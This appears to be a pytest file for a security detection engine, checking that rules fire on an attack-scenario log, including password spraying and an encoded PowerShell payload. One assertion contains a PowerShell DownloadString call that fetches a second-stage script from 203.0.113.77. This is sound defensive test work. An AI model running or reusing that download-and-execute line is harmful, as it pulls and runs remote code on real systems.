from pathlib import Path

from detector.engine import decode_powershell, load_events, load_rules, run

ROOT = Path(__file__).resolve().parent.parent
RULES = load_rules(ROOT / "rules")


def fired(events_file):
    return run(RULES, load_events(ROOT / "data" / events_file))


def test_no_false_positives_on_benign_baseline():
    assert fired("baseline_benign.jsonl") == []


def test_every_rule_fires_on_attack_scenario():
    ids = {a.rule_id for a in fired("attack_scenario.jsonl")}
    assert ids == {"R001", "R002", "R003", "R004", "R005", "R006", "R007"}


def test_attack_chain_order():
    chain = [a.rule_id for a in fired("attack_scenario.jsonl") if a.rule_id != "R001"]
    assert chain == ["R002", "R003", "R004", "R005", "R006", "R007"]


def test_spray_success_identifies_compromised_user():
    a = next(a for a in fired("attack_scenario.jsonl") if a.rule_id == "R003")
    assert "jsmith" in a.summary and a.severity == "critical"


def test_powershell_payload_is_decoded():
    a = next(a for a in fired("attack_scenario.jsonl") if a.rule_id == "R004")
    assert "DownloadString('http://203.0.113.77/stage2.ps1')" in a.summary


def test_one_alert_per_burst():
    assert sum(a.rule_id == "R001" for a in fired("attack_scenario.jsonl")) == 1


def test_decoder_ignores_plain_commands():
    assert decode_powershell("powershell.exe Get-Process") is None
